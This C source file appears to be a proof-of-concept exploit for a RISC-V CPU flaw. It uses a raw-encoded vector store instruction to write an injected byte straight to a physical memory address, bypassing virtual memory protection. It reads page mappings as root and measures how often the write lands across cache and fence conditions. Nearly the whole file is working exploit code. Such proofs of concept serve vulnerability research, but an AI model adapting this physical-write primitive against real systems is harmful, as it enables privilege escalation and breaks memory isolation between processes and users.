// NOTE: compile with any vector extension, e.g., -march="rv64gzve64x"

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

#define ITERATIONS 10000

#define ORIGINAL_VALUE 0xAB
#define INJECTED_VALUE 0xFC
#define SEPERATOR "===================================================\n\n"

uint64_t PHYS_ADDR = 0x0;
uint64_t VIRT_ADDR = 0x0;

size_t get_physical_address(size_t vaddr) {
  if (geteuid() != 0) {
    printf("Getting the physical address requires using sudo/root.\n");
    exit(EXIT_FAILURE);
  }
  int fd = open("/proc/self/pagemap", O_RDONLY);
  uint64_t virtual_addr = (uint64_t)vaddr;
  size_t value = 0;
  off_t offset = (virtual_addr / 4096) * sizeof(value);
  int got = pread(fd, &value, sizeof(value), offset);
  if(got != sizeof(value)) {
      return 0;
  }
  close(fd);
  return (value << 12) | ((size_t)vaddr & 0xFFFULL);
}

static inline void maccess(void *addr) {
  asm volatile("ld a7, (%0)" : : "r"(addr) : "a7", "memory");
}

static inline void mfence() {
  asm volatile ("fence");
}

static inline void flush(void *addr) {
  asm volatile("xor a7, a7, a7\n"
               "add a7, a7, %0\n"
               ".long 0x278800b" // DCACHE.CIVA a7
               :
               : "r"(addr)
               : "a7", "memory");
}

// Flushes virtual address from the I-Cache
static inline void iflush(void* addr) {
    asm volatile("xor a7, a7, a7\n"
                 "add a7, a7, %0\n"
                 ".long 0x308800b" // ICACHE.IVA a7
                 : : "r"(addr) : "a7","memory"); 
}


char __attribute__((aligned(4096))) buffer[2<<20];

static void evict() {
    for (unsigned i = 0; i < sizeof(buffer); i+=4096) {
        maccess(&buffer[i]);
    }
    asm volatile("fence\n\t");
}

void reset_exploit() {
    *(char*)VIRT_ADDR = ORIGINAL_VALUE;
    evict();
    mfence();
}

void run_exploit() {
    asm volatile(
            "vsetvli x0, x0, e16, m1\n\t"
            "vmv.v.x v8, %1\n\t"
            "mv gp, %0\n\t"
            /* vse1024.v v1, 0(gp) */
            ".fill 1, 4, 0xf201f0a7\n\t"
            "fence" :: "r"(PHYS_ADDR), "r"(INJECTED_VALUE) : "a5", "gp");
}

int check_exploit() {
    return *(char*)VIRT_ADDR == INJECTED_VALUE;
}

int main() {
    memset(buffer, 0xff, sizeof(buffer));

    volatile uint64_t* target = mmap(NULL, sizeof(*target), 
            PROT_READ | PROT_WRITE, 
            MAP_ANONYMOUS | MAP_PRIVATE, 
            -1, 0);
    *target = 0xcaaa;


    VIRT_ADDR = (uint64_t)target;
    PHYS_ADDR = get_physical_address(VIRT_ADDR);

    printf("Virtual address:  %16lx\n", VIRT_ADDR);
    printf("Physical address: %16lx\n\n", PHYS_ADDR);

    printf("[!] Initial memory cache state is uncached\n");
    printf(SEPERATOR);

    printf("[+] Maccess (non-dirty) *before* + evict *after*");
    int worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        maccess((void*)VIRT_ADDR);
        mfence();

        run_exploit();

        mfence();
        evict();
        mfence();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf("[+] Maccess (non-dirty) *before* + flush *after*");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        maccess((void*)VIRT_ADDR);
        mfence();

        run_exploit();

        mfence();
        flush((void*)VIRT_ADDR);
        mfence();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf("[+] Maccess (non-dirty) *before* + nothing *after*");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        maccess((void*)VIRT_ADDR);
        mfence();

        run_exploit();

        mfence();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf(SEPERATOR);

    printf("[+] Maccess (dirty) *before* + evict *after*");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        *(char*)VIRT_ADDR = 0xff;
        mfence();

        run_exploit();

        mfence();
        evict();
        mfence();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf("[+] Maccess (dirty) *before* + flush *after*");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        *(char*)VIRT_ADDR = 0xff;
        mfence();

        run_exploit();

        mfence();
        flush((void*)VIRT_ADDR);
        mfence();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf("[+] Maccess (dirty) *before* + nothing *after*");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        *(char*)VIRT_ADDR = 0xff;
        mfence();

        run_exploit();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf(SEPERATOR);

    printf("[+] Fence *before* and *after*");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        maccess((void*)VIRT_ADDR);
        mfence();

        run_exploit();
        mfence();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf("[+] Fence *before* and flush *after*");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        maccess((void*)VIRT_ADDR);
        mfence();

        run_exploit();
        mfence();
        flush((void*)VIRT_ADDR);
        mfence();
        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf(SEPERATOR);

    printf("[+] Maccess + Flush *before* and M+F *after*");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();


        maccess((void*)VIRT_ADDR);
        mfence();
        flush((void*)VIRT_ADDR);
        mfence();

        run_exploit();

        maccess((void*)VIRT_ADDR);
        mfence();
        flush((void*)VIRT_ADDR);
        mfence();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf("[+] Maccess + IFlush *before* ");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();
        
        maccess((void*)VIRT_ADDR);
        mfence();
        iflush((void*)VIRT_ADDR);
        mfence();
        
        run_exploit();

        worked += check_exploit();
    }
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);


}
